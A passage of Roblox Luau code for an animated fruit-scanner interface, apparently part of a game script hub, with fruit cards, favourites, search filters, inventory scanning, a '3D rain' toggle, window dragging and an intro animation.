----------------------------------------------------------------------------------------------------
local applyFilter

local function toggleFav(f)
	if favs[f.name] then
		favs[f.name] = nil
		toast("💔  " .. f.name .. " removed", rgb(160, 185, 220))
	else
		favs[f.name] = true
		toast("⭐  " .. f.name .. " added to favorites", rgb(255, 210, 80))
	end
	local c = cards[f]
	if c then
		c.fav.TextTransparency = favs[f.name] and 0 or 0.75
		press(c.favScale)
	end
	renderFav()
	if currentFilter == "Fav" then
		applyFilter(false)
	end
	updateStatus()
end

local function createFruitCard(f, orderIndex)
	if cards[f] then return cards[f] end
	local btn = new("TextButton", {
		Parent = grid,
		Name = f.name,
		LayoutOrder = orderIndex,
		BackgroundColor3 = WHITE,
		BackgroundTransparency = 0.94,
		Text = "",
		AutoButtonColor = false,
		ClipsDescendants = true,
		Visible = false,
	}, { corner(12) })

	local isMythic = f.rarity == "Mythical"
	local st = stroke(isMythic and WHITE or (RARITY[f.rarity] or SOFT), 1, 0.6)
	st.Parent = btn
	if isMythic then
		local rg = new("UIGradient", {
			Parent = st,
			Color = seq(
				0, rgb(255, 80, 80),
				0.2, rgb(255, 200, 60),
				0.4, rgb(90, 255, 140),
				0.6, rgb(60, 200, 255),
				0.8, rgb(170, 90, 255),
				1, rgb(255, 80, 80)
			),
		})
		table.insert(rainbowStrokes, rg)
	end

	new("Frame", {
		Parent = btn,
		AnchorPoint = Vector2.new(0, 1),
		Position = UDim2.fromScale(0, 1),
		Size = UDim2.fromScale(1, 0.5),
		BackgroundColor3 = f.c1,
		BackgroundTransparency = 0.85,
		BorderSizePixel = 0,
		ZIndex = 0,
	}, { corner(12), new("UIGradient", { Rotation = 90, Transparency = NumberSequence.new(1, 0) }) })

	local sc = new("UIScale", { Parent = btn })

	local shine = new("Frame", {
		Parent = btn,
		AnchorPoint = Vector2.new(0.5, 0.5),
		Position = UDim2.fromScale(-0.4, 0.5),
		Size = UDim2.new(0.45, 0, 1, -14),
		BackgroundColor3 = WHITE,
		BackgroundTransparency = 0.75,
		BorderSizePixel = 0,
		ZIndex = 5,
	}, { corner(), new("UIGradient", { Transparency = nseq(0, 1, 0.5, 0.3, 1, 1) }) })

	local logo = makeLogo(f, 44)
	logo.AnchorPoint = Vector2.new(0.5, 0)
	logo.Position = UDim2.new(0.5, 0, 0, 8)
	logo.Parent = btn

	local nameL = label(btn, {
		AnchorPoint = Vector2.new(0.5, 0),
		Position = UDim2.new(0.5, 0, 0, 56),
		Size = UDim2.new(1, -6, 0, 14),
		Text = f.name,
		TextSize = 11,
		TextXAlignment = Enum.TextXAlignment.Center,
		TextTruncate = Enum.TextTruncate.AtEnd,
	})
	textStroke(0.55).Parent = nameL
	label(btn, {
		AnchorPoint = Vector2.new(0.5, 0),
		Position = UDim2.new(0.5, 0, 0, 71),
		Size = UDim2.new(1, -6, 0, 10),
		Text = string.upper(f.rarity),
		Font = Enum.Font.GothamBlack,
		TextSize = 7,
		TextColor3 = RARITY[f.rarity] or SOFT,
		TextXAlignment = Enum.TextXAlignment.Center,
	})

	local favB = new("TextButton", {
		Parent = btn,
		Position = UDim2.fromOffset(3, 3),
		Size = UDim2.fromOffset(18, 18),
		BackgroundTransparency = 1,
		Text = "⭐",
		TextSize = 10,
		Font = Enum.Font.GothamBold,
		TextTransparency = 0.75,
		AutoButtonColor = false,
		ZIndex = 6,
	})
	local favS = new("UIScale", { Parent = favB })

	local check = new("Frame", {
		Parent = btn,
		AnchorPoint = Vector2.new(1, 0),
		Position = UDim2.new(1, -4, 0, 4),
		Size = UDim2.fromOffset(13, 13),
		BackgroundColor3 = GREEN,
		BorderSizePixel = 0,
		Visible = false,
		ZIndex = 6,
	}, { corner() })
	new("Frame", {
		Parent = check,
		AnchorPoint = Vector2.new(0.5, 0.5),
		Position = UDim2.new(0.5, -2, 0.5, 1),
		Size = UDim2.fromOffset(4, 2),
		Rotation = 45,
		BackgroundColor3 = WHITE,
		BorderSizePixel = 0,
		ZIndex = 7,
	})
	new("Frame", {
		Parent = check,
		AnchorPoint = Vector2.new(0.5, 0.5),
		Position = UDim2.new(0.5, 1, 0.5, 0),
		Size = UDim2.fromOffset(7, 2),
		Rotation = -50,
		BackgroundColor3 = WHITE,
		BorderSizePixel = 0,
		ZIndex = 7,
	})

	bind(btn.MouseEnter, function()
		tween(sc, 0.3, { Scale = 1.05 }, Enum.EasingStyle.Back)
		tween(logo, 0.4, { Rotation = 12, Position = UDim2.new(0.5, 0, 0, 5) }, Enum.EasingStyle.Back)
		shine.Position = UDim2.fromScale(-0.4, 0.5)
		tween(shine, 0.6, { Position = UDim2.fromScale(1.4, 0.5) }, Enum.EasingStyle.Sine)
	end)
	bind(btn.MouseLeave, function()
		tween(sc, 0.25, { Scale = 1 })
		tween(logo, 0.4, { Rotation = 0, Position = UDim2.new(0.5, 0, 0, 8) }, Enum.EasingStyle.Back)
	end)
	bind(btn.Activated, function()
		press(sc)
		pulse(btn, f.c1)
		shine.Position = UDim2.fromScale(-0.4, 0.5)
		tween(shine, 0.5, { Position = UDim2.fromScale(1.4, 0.5) }, Enum.EasingStyle.Sine)
		selectFruit(f)
	end)
	bind(favB.Activated, function()
		toggleFav(f)
	end)

	cards[f] = { btn = btn, stroke = st, scale = sc, fav = favB, favScale = favS, check = check, logo = logo }
	return cards[f]
end

for i, f in ipairs(FRUITS) do
	createFruitCard(f, i)
end

----------------------------------------------------------------------------------------------------
-- SEARCH + FILTER + RUN HUB.ONSCAN
----------------------------------------------------------------------------------------------------
local function popIn(list)
	for i, f in ipairs(list) do
		if i > 12 then
			break
		end
		local sc = cards[f] and cards[f].scale
		if sc then
			sc.Scale = 0.6
			task.delay((i - 1) * 0.025, function()
				tween(sc, 0.4, { Scale = 1 }, Enum.EasingStyle.Back)
			end)
		end
	end
end

local function isFruitScanned(f)
	if ScannedCache[f.name] then return true end
	for _, data in pairs(ScannedCache) do
		if data.display:lower() == f.name:lower() or (f.storageKey and data.storage:lower() == f.storageKey:lower()) then
			return true
		end
	end
	return false
end

applyFilter = function(pickFirst, animate)
	local q = string.lower(searchBox.Text):gsub("^%s+", ""):gsub("%s+$", "")
	clearBtn.Visible = q ~= ""
	local shown, starts, contains = {}, nil, nil
	for _, f in ipairs(FRUITS) do
		local n = string.lower(f.name)
		local scanned = isFruitScanned(f)
		local passFilter = currentFilter == "All"
			or (currentFilter == "Fav" and favs[f.name] == true)
			or f.rarity == currentFilter
		local passSearch = q == "" or string.find(n, q, 1, true) ~= nil
		local hit = scanned and passFilter and passSearch
		if cards[f] then
			cards[f].btn.Visible = hit
		end
		if hit then
			table.insert(shown, f)
			if q ~= "" then
				if not starts and string.sub(n, 1, #q) == q then
					starts = f
				end
				if not contains then
					contains = f
				end
			end
		end
	end
	noResult.Visible = #shown == 0
	if #shown == 0 then
		if isScanning then
			noResultText.Text = "Scanning inventory..."
			noResultSub.Text = "Pulling 3D fruit models from bag"
		elseif getScannedCount() == 0 then
			noResultText.Text = "No scanned fruits"
			noResultSub.Text = "Store fruits in bag & press 🎲"
		elseif currentFilter == "Fav" and q == "" then
			noResultText.Text = "No favorites yet"
			noResultSub.Text = "Tap the ⭐ on a scanned fruit"
		else
			noResultText.Text = "No scanned fruit found"
			noResultSub.Text = "Try another name or filter"
		end
	end
	grid.CanvasPosition = Vector2.new(0, 0)
	if animate then
		popIn(shown)
	end
	if q ~= "" and (pickFirst or starts) then
		selectFruit(starts or contains)
	end
end

local function runScan(filterMode)
	if isScanning then return end
	isScanning = true
	rarityPill.Text = "SCANNING..."
	applyFilter(false, false)

	task.spawn(function()
		pcall(Hub.OnScan, filterMode or "all", updateStatus, function(cached)
			local rarityName = RARITY_NAMES[cached.rarity] or "Common"
			local uiFruit = FRUIT_BY_NAME[cached.display]
				or FRUIT_BY_NAME[cached.display:lower()]
				or FRUIT_BY_NAME[cached.storage:lower()]

			if not uiFruit then
				uiFruit = {
					name = cached.display,
					rarity = rarityName,
					storageKey = cached.storage,
					c1 = RARITY[rarityName] or WHITE,
					c2 = ACC2,
					emoji = "🍎",
					image = cached.sprite and cached.sprite.Image or nil,
					image_rect_offset = cached.sprite and cached.sprite.ImageRectOffset or Vector2.zero,
					image_rect_size = cached.sprite and cached.sprite.ImageRectSize or Vector2.zero,
				}
				table.insert(FRUITS, uiFruit)
				FRUIT_BY_NAME[cached.display] = uiFruit
				FRUIT_BY_NAME[cached.display:lower()] = uiFruit
				createFruitCard(uiFruit, #FRUITS)
			elseif cached.sprite and cached.sprite.Image and cached.sprite.Image ~= "" and (not uiFruit.image or uiFruit.image == "") then
				uiFruit.image = cached.sprite.Image
				uiFruit.image_rect_offset = cached.sprite.ImageRectOffset or Vector2.zero
				uiFruit.image_rect_size = cached.sprite.ImageRectSize or Vector2.zero
				if cards[uiFruit] and cards[uiFruit].logo then
					cards[uiFruit].logo:Destroy()
					local newLogo = makeLogo(uiFruit, 44)
					newLogo.AnchorPoint = Vector2.new(0.5, 0)
					newLogo.Position = UDim2.new(0.5, 0, 0, 8)
					newLogo.Parent = cards[uiFruit].btn
					cards[uiFruit].logo = newLogo
				end
			end

			applyFilter(false, false)
			if not selected then
				selectFruit(uiFruit, true)
			end
		end)

		isScanning = false
		if selected then
			rarityPill.Text = string.upper(selected.rarity)
		else
			rarityPill.Text = "PICK A FRUIT"
			nameLabel.Text = "Pick a fruit"
		end
		applyFilter(false, true)
		updateStatus()
		toast("✅  Scanned " .. getScannedCount() .. " fruits!", GREEN)
	end)
end

bind(searchBox:GetPropertyChangedSignal("Text"), function()
	applyFilter(false, false)
end)
bind(searchBox.Focused, function()
	tween(searchStroke, 0.25, { Color = ACC1, Transparency = 0, Thickness = 1.5 })
	tween(focusBar, 0.35, { Size = UDim2.new(1, -24, 0, 2) })
end)
bind(searchBox.FocusLost, function(enter)
	tween(searchStroke, 0.25, { Color = ACC2, Transparency = 0.5, Thickness = 1.2 })
	tween(focusBar, 0.3, { Size = UDim2.new(0, 0, 0, 2) })
	if enter then
		applyFilter(true, false)
		if selected then
			toast("🔍  Found " .. selected.name .. "!", selected.c1)
		end
	end
end)
bind(clearBtn.Activated, function()
	searchBox.Text = ""
	applyFilter(false, true)
end)

for key, c in pairs(chips) do
	bind(c.btn.Activated, function()
		currentFilter = key
		pulse(c.holder, nil, 11)
		renderChips()
		applyFilter(false, true)
	end)
end

bind(favBtn.Activated, function()
	if selected then
		press(favScale)
		toggleFav(selected)
	end
end)

bind(clearWorldBtn.Activated, function()
	clearSpawnedFruits()
	toast("🧹  Cleared all 3D fruits", SOFT)
end)

----------------------------------------------------------------------------------------------------
-- RAIN & DICE SCAN BUTTONS
----------------------------------------------------------------------------------------------------
local function setRain(on)
	if on and not selected then
		task.spawn(function()
			local p = UDim2.fromOffset(10, SEARCH_Y)
			for i = 1, 4 do
				tween(searchFrame, 0.05, { Position = p + UDim2.fromOffset(i % 2 == 0 and -6 or 6, 0) }).Completed:Wait()
			end
			tween(searchFrame, 0.05, { Position = p })
		end)
		tween(searchStroke, 0.2, { Color = RED, Transparency = 0 })
		toast("👆  Pick a scanned fruit first!", RED)
		return
	end
	raining = on
	rainButton.btn.Text = on and "⛔  STOP" or "☔  RAIN"
	rainButton.grad.Color = on and ColorSequence.new(rgb(255, 80, 90), rgb(255, 150, 60)) or ColorSequence.new(ACC1, ACC2)
	tween(liveDot, 0.3, { BackgroundColor3 = on and GREEN or DIM })
	if selected then
		if not on then
			toast("🌤️  Rain OFF", SOFT)
		end
		trigger3DRain(selected, on)
	end
	updateStatus()
end

bind(rainButton.btn.Activated, function()
	setRain(not raining)
end)

bind(scanDiceButton.btn.Activated, function()
	if not isScanning then
		runScan(currentFilter)
	else
		toast("⏳  Already scanning...", ACC1)
	end
end)

----------------------------------------------------------------------------------------------------
-- MINIMIZE / CLOSE
----------------------------------------------------------------------------------------------------
local minimized = false
bind(minBtn.Activated, function()
	minimized = not minimized
	press(minScale)
	pulse(minBtn, nil, 9)
	minLine.Visible = not minimized
	maxBox.Visible = minimized
	if minimized then
		tween(window, 0.45, { Size = UDim2.fromOffset(CONFIG.Width, BAR_H) })
		task.delay(0.35, function()
			if minimized then
				body.Visible = false
			end
		end)
	else
		body.Visible = true
		tween(window, 0.55, { Size = UDim2.fromOffset(CONFIG.Width, curHeight) }, Enum.EasingStyle.Back)
	end
end)

local closing = false
bind(closeBtn.Activated, function()
	if closing then
		return
	end
	closing = true
	press(closeScale)
	raining = false
	rainGeneration += 1
	tween(uiScale, 0.4, { Scale = 0 }, Enum.EasingStyle.Back, Enum.EasingDirection.In)
	task.delay(0.45, function()
		for _, c in ipairs(connections) do
			pcall(function() c:Disconnect() end)
		end
		gui:Destroy()
	end)
end)

----------------------------------------------------------------------------------------------------
-- DRAG (mouse + touch)
----------------------------------------------------------------------------------------------------
local dragging, dragStart, startPos = false, nil, nil

local function clampToScreen(pos)
	local vs = gui.AbsoluteSize
	local cx = vs.X * pos.X.Scale + pos.X.Offset
	local cy = vs.Y * pos.Y.Scale + pos.Y.Offset
	cx = math.clamp(cx, 40, math.max(41, vs.X - 40))
	cy = math.clamp(cy, 24, math.max(25, vs.Y - 24))
	return UDim2.fromOffset(cx, cy)
end

bind(bar.InputBegan, function(input)
	if isPointer(input) then
		dragging = true
		dragStart = input.Position
		startPos = clampToScreen(window.Position)
		window.Position = startPos
		tween(border, 0.2, { Thickness = 3 })
	end
end)
bind(UserInputService.InputChanged, function(input)
	if dragging and isMove(input) then
		local delta = input.Position - dragStart
		window.Position = clampToScreen(startPos + UDim2.fromOffset(delta.X, delta.Y))
	end
end)
bind(UserInputService.InputEnded, function(input)
	if dragging and isPointer(input) then
		dragging = false
		tween(border, 0.3, { Thickness = 2 })
	end
end)

bind(UserInputService.InputBegan, function(input, gameProcessed)
	if not gameProcessed and input.KeyCode == CONFIG.ToggleKey then
		window.Visible = not window.Visible
	end
end)

----------------------------------------------------------------------------------------------------
-- ANIMATION LOOP
----------------------------------------------------------------------------------------------------
local clock = 0
local waveT = 0
local shineT = 0

bind(RunService.Heartbeat, function(dt)
	clock += dt

	borderGrad.Rotation = (borderGrad.Rotation + dt * 90) % 360
	mainGrad.Rotation = 125 + math.sin(clock * 0.5) * 20
	barLineGrad.Offset = Vector2.new(math.sin(clock * 0.8) * 0.3, 0)
	iconOrbGrad.Rotation = (iconOrbGrad.Rotation + dt * 60) % 360
	iconLabel.Rotation = math.sin(clock * 2) * 7
	iconLabel.Position = UDim2.fromOffset(math.sin(clock * 1.3) * 1.5, math.sin(clock * 2.6) * 1.5)
	iconScale.Scale = 1 + math.sin(clock * 2.6) * 0.05
	for _, d in ipairs(iconDrops) do
		local t = (clock * 1.4 + d.phase) % 1
		d.obj.Position = UDim2.fromScale(d.x, 0.6 + t * 0.4)
		d.obj.BackgroundTransparency = t
	end

	ringGrad.Rotation = (ringGrad.Rotation + dt * 200) % 360
	ring2Grad.Rotation = (ring2Grad.Rotation - dt * 120) % 360
	washGrad.Offset = Vector2.new(math.sin(clock * 0.9) * 0.15, 0)
	glowDisk.Size = UDim2.fromOffset(74 + math.sin(clock * 2) * 4, 74 + math.sin(clock * 2) * 4)

	for i, o in ipairs(orbiters) do
		local a = clock * 1.6 + (i - 1) * (math.pi * 2 / 3)
		o.Position = UDim2.new(0.5, math.cos(a) * 40, 0.5, math.sin(a) * 40)
	end

	for _, s in ipairs(stars) do
		s.obj.BackgroundTransparency = 0.55 + math.sin(clock * s.speed + s.phase) * 0.4
	end

	for _, g in ipairs(rainbowStrokes) do
		g.Rotation = (g.Rotation + dt * 120) % 360
	end

	if currentLogo and currentLogo.Parent then
		currentLogo.Position = UDim2.new(0.5, 0, 0.5, math.sin(clock * 2.2) * 3)
	end

	if raining then
		liveDot.BackgroundTransparency = 0.5 + math.sin(clock * 6) * 0.5
		rainButton.grad.Rotation = math.sin(clock * 3) * 40
	else
		liveDot.BackgroundTransparency = 0
		rainButton.grad.Rotation = 0
	end

	waveT += dt
	if selected and waveT > (raining and 0.6 or 1.2) then
		waveT = 0
		wave(selected.c1)
	end

	shineT += dt
	if shineT > 2.6 then
		shineT = 0
		sweepShine(rainButton.shine)
		task.delay(0.3, function()
			sweepShine(scanDiceButton.shine)
		end)
	end
end)

----------------------------------------------------------------------------------------------------
-- RESPONSIVE
----------------------------------------------------------------------------------------------------
local opened = false

local function applyLayout()
	local s, h = computeLayout()
	curHeight = h
	toastScale.Scale = s
	uiScale.Scale = s
	if not minimized then
		window.Size = UDim2.fromOffset(CONFIG.Width, h)
	end
	window.Position = clampToScreen(window.Position)
end

bind(gui:GetPropertyChangedSignal("AbsoluteSize"), function()
	if opened and not closing then
		applyLayout()
	end
end)

----------------------------------------------------------------------------------------------------
-- INTRO + OPEN + AUTO SCAN
----------------------------------------------------------------------------------------------------
local function playIntro()
	local s = computeLayout()
	local group = new("CanvasGroup", {
		Parent = gui,
		AnchorPoint = Vector2.new(0.5, 0.5),
		Position = UDim2.fromScale(0.5, 0.5),
		Size = UDim2.fromOffset(340, 130),
		BackgroundTransparency = 1,
		GroupTransparency = 0,
	})
	local groupScale = new("UIScale", { Parent = group, Scale = s })

	local row = new("Frame", {
		Parent = group,
		AnchorPoint = Vector2.new(0.5, 0),
		Position = UDim2.new(0.5, 0, 0, 10),
		Size = UDim2.new(1, 0, 0, 56),
		BackgroundTransparency = 1,
	}, {
		new("UIListLayout", {
			FillDirection = Enum.FillDirection.Horizontal,
			HorizontalAlignment = Enum.HorizontalAlignment.Center,
			SortOrder = Enum.SortOrder.LayoutOrder,
		}),
	})

	local letters = {}
	local text = CONFIG.Title
	for i = 1, #text do
		local ch = string.sub(text, i, i)
		local w = ch == " " and 14 or textWidth(ch, 44, Enum.Font.FredokaOne) + 1
		local holder = new("Frame", {
			Parent = row,
			Size = UDim2.fromOffset(w, 56),
			BackgroundTransparency = 1,
			LayoutOrder = i,
		})
		if ch ~= " " then
			local l = label(holder, {
				Position = UDim2.fromOffset(0, -40),
				Size = UDim2.fromScale(1, 1),
				Text = ch,
				Font = Enum.Font.FredokaOne,
				TextSize = 44,
				TextTransparency = 1,
				TextXAlignment = Enum.TextXAlignment.Center,
			})
			local ls = new("UIStroke", { Parent = l, Color = rgb(5, 15, 45), Thickness = 2.5, Transparency = 1 })
			new("UIGradient", { Parent = l, Rotation = 90, Color = ColorSequence.new(WHITE, (i % 2 == 0) and ACC3 or ACC1) })
			table.insert(letters, { l = l, s = ls })
		end
	end

	local track = new("Frame", {
		Parent = group,
		AnchorPoint = Vector2.new(0.5, 0),
		Position = UDim2.new(0.5, 0, 0, 82),
		Size = UDim2.fromOffset(180, 5),
		BackgroundColor3 = rgb(25, 40, 80),
		BackgroundTransparency = 0.2,
		BorderSizePixel = 0,
	}, { corner() })
	local fill = new("Frame", {
		Parent = track,
		Size = UDim2.fromScale(0, 1),
		BackgroundColor3 = WHITE,
		BorderSizePixel = 0,
	}, { corner(), new("UIGradient", { Color = seq(0, ACC1, 0.5, ACC2, 1, ACC3) }) })
	local sub = label(group, {
		AnchorPoint = Vector2.new(0.5, 0),
		Position = UDim2.new(0.5, 0, 0, 94),
		Size = UDim2.new(1, 0, 0, 14),
		Text = "Loading scanner...",
		Font = Enum.Font.GothamBold,
		TextSize = 11,
		TextColor3 = SOFT,
		TextTransparency = 1,
		TextXAlignment = Enum.TextXAlignment.Center,
	})

	for i, item in ipairs(letters) do
		task.delay((i - 1) * 0.05, function()
			tween(item.l, 0.55, { Position = UDim2.fromOffset(0, 0), TextTransparency = 0 }, Enum.EasingStyle.Back)
			tween(item.s, 0.55, { Transparency = 0 })
		end)
	end
	tween(sub, 0.4, { TextTransparency = 0 })
	tween(fill, 1.1, { Size = UDim2.fromScale(1, 1) }, Enum.EasingStyle.Quad, Enum.EasingDirection.InOut)

	task.wait(1.2)
	sub.Text = "Ready!"
	task.wait(0.2)
	tween(group, 0.35, { GroupTransparency = 1 })
	tween(groupScale, 0.35, { Scale = s * 1.12 })
	task.wait(0.35)
	group:Destroy()
end

local function openWindow()
	local s, h = computeLayout()
	curHeight = h
	toastScale.Scale = s
	window.Size = UDim2.fromOffset(CONFIG.Width, h)
	tween(uiScale, 0.7, { Scale = s }, Enum.EasingStyle.Back)
	task.delay(0.7, function()
		opened = true
	end)
	runScan("all")
end

renderChips()
applyFilter(false, false)
updateStatus()
task.wait()
if CONFIG.ShowIntro then
	playIntro()
end
openWindow()
